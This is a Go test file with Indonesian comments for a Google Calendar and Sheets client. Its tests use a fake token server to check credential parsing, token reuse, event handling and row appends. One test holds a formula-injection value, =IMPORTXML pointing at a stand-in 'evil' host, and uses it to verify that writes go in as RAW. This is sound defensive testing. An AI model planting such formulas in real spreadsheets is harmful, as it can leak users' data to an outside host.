package google

import (
	"context"
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"encoding/base64"
	"encoding/json"
	"encoding/pem"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"
)

// kunciUji membuat satu kunci RSA kecil dan berkas service account palsu yang
// menunjuk ke server uji. Kecil (1024 bit) karena ini soal bentuk, bukan soal
// kekuatan kripto, dan 2048 bit memperlambat setiap uji di berkas ini.
func kunciUji(t *testing.T, tokenURL string) []byte {
	t.Helper()
	key, err := rsa.GenerateKey(rand.Reader, 1024)
	if err != nil {
		t.Fatal(err)
	}
	der, err := x509.MarshalPKCS8PrivateKey(key)
	if err != nil {
		t.Fatal(err)
	}
	pemText := string(pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}))
	raw, err := json.Marshal(map[string]string{
		"type":         "service_account",
		"client_email": "asisten@proyek-uji.iam.gserviceaccount.com",
		"private_key":  pemText,
		"token_uri":    tokenURL,
	})
	if err != nil {
		t.Fatal(err)
	}
	return raw
}

// googlePalsu adalah Google secukupnya: satu endpoint token dan apa pun yang
// didaftarkan pemanggil.
type googlePalsu struct {
	*httptest.Server
	mu       sync.Mutex
	diminta  []string
	badan    map[string]string
	tokenHit int
	jawab    map[string]string
	status   map[string]int
}

func serverPalsu(t *testing.T) *googlePalsu {
	t.Helper()
	g := &googlePalsu{badan: map[string]string{}, jawab: map[string]string{}, status: map[string]int{}}
	mux := http.NewServeMux()
	mux.HandleFunc("/token", func(w http.ResponseWriter, r *http.Request) {
		g.mu.Lock()
		g.tokenHit++
		g.mu.Unlock()
		_ = r.ParseForm()
		if r.FormValue("grant_type") != "urn:ietf:params:oauth:grant-type:jwt-bearer" {
			http.Error(w, `{"error":"unsupported_grant_type"}`, http.StatusBadRequest)
			return
		}
		// Assertion harus tiga bagian base64url, dan klaimnya harus menyebut
		// scope yang kita minta. Tanpa pemeriksaan ini, JWT yang salah bentuk
		// tetap akan membuat uji hijau.
		bagian := strings.Split(r.FormValue("assertion"), ".")
		if len(bagian) != 3 {
			http.Error(w, `{"error":"invalid_grant"}`, http.StatusBadRequest)
			return
		}
		klaim, err := base64.RawURLEncoding.DecodeString(bagian[1])
		if err != nil || !strings.Contains(string(klaim), ScopeCalendar) || !strings.Contains(string(klaim), ScopeSheets) {
			http.Error(w, `{"error":"invalid_scope"}`, http.StatusBadRequest)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"access_token":"tok-123","expires_in":3600,"token_type":"Bearer"}`))
	})
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		if got := r.Header.Get("Authorization"); got != "Bearer tok-123" {
			http.Error(w, `{"error":{"message":"token tidak dibawa"}}`, http.StatusUnauthorized)
			return
		}
		body := make([]byte, 0)
		if r.Body != nil {
			buf := make([]byte, 64<<10)
			n, _ := r.Body.Read(buf)
			body = buf[:n]
		}
		g.mu.Lock()
		kunci := r.Method + " " + r.URL.Path
		g.diminta = append(g.diminta, kunci+"?"+r.URL.RawQuery)
		g.badan[kunci] = string(body)
		jawab, ada := g.jawab[kunci]
		kode := g.status[kunci]
		g.mu.Unlock()
		if !ada {
			http.Error(w, `{"error":{"message":"tidak dipasang: `+kunci+`"}}`, http.StatusNotFound)
			return
		}
		if kode == 0 {
			kode = http.StatusOK
		}
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(kode)
		_, _ = w.Write([]byte(jawab))
	})
	g.Server = httptest.NewServer(mux)
	t.Cleanup(g.Close)
	return g
}

func (g *googlePalsu) pasang(kunci, jawab string) {
	g.mu.Lock()
	defer g.mu.Unlock()
	g.jawab[kunci] = jawab
}

func (g *googlePalsu) pasangGalat(kunci string, kode int, jawab string) {
	g.mu.Lock()
	defer g.mu.Unlock()
	g.jawab[kunci], g.status[kunci] = jawab, kode
}

func (g *googlePalsu) badanDari(kunci string) string {
	g.mu.Lock()
	defer g.mu.Unlock()
	return g.badan[kunci]
}

func (g *googlePalsu) jumlahToken() int {
	g.mu.Lock()
	defer g.mu.Unlock()
	return g.tokenHit
}

func klienUji(t *testing.T, g *googlePalsu) *Client {
	t.Helper()
	creds, err := ParseCredentials(kunciUji(t, g.URL+"/token"))
	if err != nil {
		t.Fatalf("kredensial uji ditolak: %v", err)
	}
	c := New(creds)
	c.CalendarBase = g.URL + "/calendar/v3"
	c.SheetsBase = g.URL + "/v4"
	return c
}

func TestKredensialDitolakDenganAlasanYangJelas(t *testing.T) {
	for _, c := range []struct{ nama, isi, mau string }{
		{"bukan json", `bukan json`, "bukan JSON"},
		{"oauth client", `{"type":"authorized_user","client_email":"a@b","private_key":"x"}`, "bukan berkas service account"},
		{"tanpa email", `{"type":"service_account","private_key":"x"}`, "client_email"},
		{"tanpa kunci", `{"type":"service_account","client_email":"a@b"}`, "private_key"},
		{"kunci rusak", `{"type":"service_account","client_email":"a@b","private_key":"bukan pem"}`, "PEM"},
	} {
		t.Run(c.nama, func(t *testing.T) {
			_, err := ParseCredentials([]byte(c.isi))
			if err == nil {
				t.Fatal("kredensial rusak diterima")
			}
			if !strings.Contains(err.Error(), c.mau) {
				t.Errorf("alasan = %q, mau memuat %q", err, c.mau)
			}
		})
	}
}

// Token ditukar sekali lalu dipakai ulang. Menukar token pada setiap panggilan
// berarti dua kali lalu lintas untuk setiap pertanyaan teknisi.
func TestTokenDipakaiUlangSampaiKedaluwarsa(t *testing.T) {
	g := serverPalsu(t)
	c := klienUji(t, g)
	g.pasang("GET /calendar/v3/calendars/kal-1", `{"summary":"Jadwal Kunjungan","timeZone":"Asia/Jakarta"}`)

	for i := 0; i < 3; i++ {
		if _, err := c.PeriksaKalender(context.Background(), "kal-1"); err != nil {
			t.Fatalf("panggilan ke-%d gagal: %v", i+1, err)
		}
	}
	if n := g.jumlahToken(); n != 1 {
		t.Errorf("token ditukar %d kali untuk 3 panggilan, mau 1", n)
	}

	// Maju melewati masa berlakunya: token baru ditukar.
	c.now = func() time.Time { return time.Now().Add(2 * time.Hour) }
	if _, err := c.PeriksaKalender(context.Background(), "kal-1"); err != nil {
		t.Fatal(err)
	}
	if n := g.jumlahToken(); n != 2 {
		t.Errorf("token kedaluwarsa tidak ditukar ulang (hit=%d)", n)
	}
}

func TestListEventsMelewatiAcaraYangDibatalkan(t *testing.T) {
	g := serverPalsu(t)
	c := klienUji(t, g)
	g.pasang("GET /calendar/v3/calendars/kal-1/events", `{"items":[
      {"id":"e1","summary":"Visit PLG-007","status":"confirmed","location":"Jl. Melati 3",
       "start":{"dateTime":"2026-11-05T09:00:00+07:00"},"end":{"dateTime":"2026-11-05T10:00:00+07:00"}},
      {"id":"e2","summary":"Visit batal","status":"cancelled",
       "start":{"dateTime":"2026-11-05T11:00:00+07:00"},"end":{"dateTime":"2026-11-05T12:00:00+07:00"}},
      {"id":"e3","summary":"Libur","status":"confirmed","start":{"date":"2026-11-06"},"end":{"date":"2026-11-07"}}]}`)

	ev, err := c.ListEvents(context.Background(), "kal-1",
		time.Date(2026, 11, 5, 0, 0, 0, 0, time.UTC), time.Date(2026, 11, 8, 0, 0, 0, 0, time.UTC), "PLG", 0)
	if err != nil {
		t.Fatal(err)
	}
	if len(ev) != 2 {
		t.Fatalf("acara terbaca = %d, mau 2 (yang dibatalkan harus dilewati): %+v", len(ev), ev)
	}
	if ev[0].Judul != "Visit PLG-007" || ev[0].Lokasi != "Jl. Melati 3" {
		t.Errorf("acara pertama = %+v", ev[0])
	}
	if ev[0].Mulai.IsZero() || ev[0].Mulai.Hour() != 9 {
		t.Errorf("jam mulai tidak terbaca: %v", ev[0].Mulai)
	}
	if !ev[1].SeharianPenuh {
		t.Error("acara tanggal-saja tidak ditandai seharian penuh")
	}
	// Kata kunci dan rentang ikut dikirim ke Google, bukan disaring di sini.
	if q := g.diminta[len(g.diminta)-1]; !strings.Contains(q, "q=PLG") || !strings.Contains(q, "singleEvents=true") {
		t.Errorf("kueri tidak membawa saringan: %s", q)
	}
}

func TestBuatEventMenutupSendiriJamSelesaiYangKosong(t *testing.T) {
	g := serverPalsu(t)
	c := klienUji(t, g)
	g.pasang("POST /calendar/v3/calendars/kal-1/events",
		`{"id":"baru-1","summary":"Visit PLG-007","htmlLink":"https://calendar.google.com/x",
		  "start":{"dateTime":"2026-11-05T09:00:00+07:00"},"end":{"dateTime":"2026-11-05T10:00:00+07:00"}}`)

	zona := time.FixedZone("WIB", 7*3600)
	mulai := time.Date(2026, 11, 5, 9, 0, 0, 0, zona)
	jadi, err := c.BuatEvent(context.Background(), "kal-1",
		Event{Judul: "Visit PLG-007", Mulai: mulai, Keterangan: "Pelanggan putus sejak pagi"}, zona)
	if err != nil {
		t.Fatal(err)
	}
	if jadi.ID != "baru-1" || jadi.Tautan == "" {
		t.Errorf("acara jadi = %+v", jadi)
	}
	badan := g.badanDari("POST /calendar/v3/calendars/kal-1/events")
	if !strings.Contains(badan, "2026-11-05T10:00:00+07:00") {
		t.Errorf("jam selesai tidak ditutup sendiri satu jam: %s", badan)
	}
	if !strings.Contains(badan, `"timeZone":"WIB"`) {
		t.Errorf("zona waktu tidak ikut dikirim: %s", badan)
	}
}

func TestBuatEventMenolakYangTidakLengkap(t *testing.T) {
	c := klienUji(t, serverPalsu(t))
	if _, err := c.BuatEvent(context.Background(), "kal-1", Event{Mulai: time.Now()}, nil); err == nil {
		t.Error("acara tanpa judul diterima")
	}
	if _, err := c.BuatEvent(context.Background(), "kal-1", Event{Judul: "x"}, nil); err == nil {
		t.Error("acara tanpa waktu mulai diterima")
	}
	if _, err := c.BuatEvent(context.Background(), "", Event{Judul: "x", Mulai: time.Now()}, nil); err == nil {
		t.Error("acara tanpa id kalender diterima")
	}
}

// Isi dari percakapan tidak boleh bisa menanam rumus di spreadsheet orang.
func TestTambahBarisMemakaiRawBukanUserEntered(t *testing.T) {
	g := serverPalsu(t)
	c := klienUji(t, g)
	g.pasang("POST /v4/spreadsheets/sheet-1/values/Log:append",
		`{"updates":{"updatedRange":"Log!A5:C5","updatedRows":1}}`)

	rentang, err := c.TambahBaris(context.Background(), "sheet-1", "Log",
		Baris{"2026-11-05", "PLG-007", "=IMPORTXML(\"http://jahat\",\"//x\")"})
	if err != nil {
		t.Fatal(err)
	}
	if rentang != "Log!A5:C5" {
		t.Errorf("rentang hasil = %q", rentang)
	}
	q := g.diminta[len(g.diminta)-1]
	if !strings.Contains(q, "valueInputOption=RAW") {
		t.Errorf("penulisan tidak memakai RAW, rumus bisa tertanam: %s", q)
	}
	if strings.Contains(q, "USER_ENTERED") {
		t.Errorf("penulisan memakai USER_ENTERED: %s", q)
	}
}

func TestTambahBarisMenolakBarisYangTerlaluLebar(t *testing.T) {
	c := klienUji(t, serverPalsu(t))
	lebar := make(Baris, ColMax+1)
	for i := range lebar {
		lebar[i] = "x"
	}
	if _, err := c.TambahBaris(context.Background(), "sheet-1", "Log", lebar); err == nil {
		t.Errorf("baris %d kolom diterima, batasnya %d", len(lebar), ColMax)
	}
	if _, err := c.TambahBaris(context.Background(), "sheet-1", "Log", nil); err == nil {
		t.Error("baris kosong diterima")
	}
}

// Yang dicari orang selalu "yang terbaru", sementara Sheets mengembalikan
// dari atas.
func TestBacaBarisMengambilYangTerakhir(t *testing.T) {
	g := serverPalsu(t)
	c := klienUji(t, g)
	g.pasang("GET /v4/spreadsheets/sheet-1/values/Log",
		`{"values":[["tanggal","pelanggan","catatan"],["01/11","PLG-001","a"],["02/11","PLG-002","b"],["03/11","PLG-003",7]]}`)

	rows, err := c.BacaBaris(context.Background(), "sheet-1", "Log", 2)
	if err != nil {
		t.Fatal(err)
	}
	if len(rows) != 2 {
		t.Fatalf("baris terbaca = %d, mau 2", len(rows))
	}
	if rows[1][1] != "PLG-003" {
		t.Errorf("baris terakhir bukan yang terbaru: %+v", rows)
	}
	// Angka harus terbaca "7", bukan "7.000000".
	if rows[1][2] != "7" {
		t.Errorf("angka di sel terbaca %q, mau \"7\"", rows[1][2])
	}
}

// Galat izin harus terbaca sebagai "belum di-share", lengkap dengan alamat
// yang harus dibagikan — itu satu-satunya langkah yang tidak bisa dikerjakan
// dari dalam aplikasi ini.
func TestGalatIzinMenyebutAlamatYangHarusDibagikan(t *testing.T) {
	g := serverPalsu(t)
	c := klienUji(t, g)
	g.pasangGalat("GET /calendar/v3/calendars/kal-1", http.StatusNotFound,
		`{"error":{"code":404,"message":"Not Found"}}`)
	g.pasangGalat("GET /v4/spreadsheets/sheet-1", http.StatusForbidden,
		`{"error":{"code":403,"message":"The caller does not have permission"}}`)

	_, err := c.PeriksaKalender(context.Background(), "kal-1")
	if err == nil || !strings.Contains(err.Error(), "asisten@proyek-uji.iam.gserviceaccount.com") {
		t.Errorf("galat kalender tidak menyebut alamat yang harus dibagikan: %v", err)
	}
	_, _, err = c.PeriksaSheet(context.Background(), "sheet-1")
	if err == nil || !strings.Contains(err.Error(), "Editor") {
		t.Errorf("galat sheet tidak menyebut izin yang dibutuhkan: %v", err)
	}
}

func TestPesanGalatTerbacaDariDuaBentuk(t *testing.T) {
	for _, c := range []struct{ isi, mau string }{
		{`{"error":{"message":"The caller does not have permission"}}`, "does not have permission"},
		{`{"error":"invalid_grant","error_description":"Invalid JWT Signature."}`, "invalid_grant: Invalid JWT Signature."},
		{`{"error_description":"sendiri saja"}`, "sendiri saja"},
		{`bukan json sama sekali`, "bukan json"},
	} {
		if got := pesanGalat([]byte(c.isi)); !strings.Contains(got, c.mau) {
			t.Errorf("pesanGalat(%s) = %q, mau memuat %q", c.isi, got, c.mau)
		}
	}
}
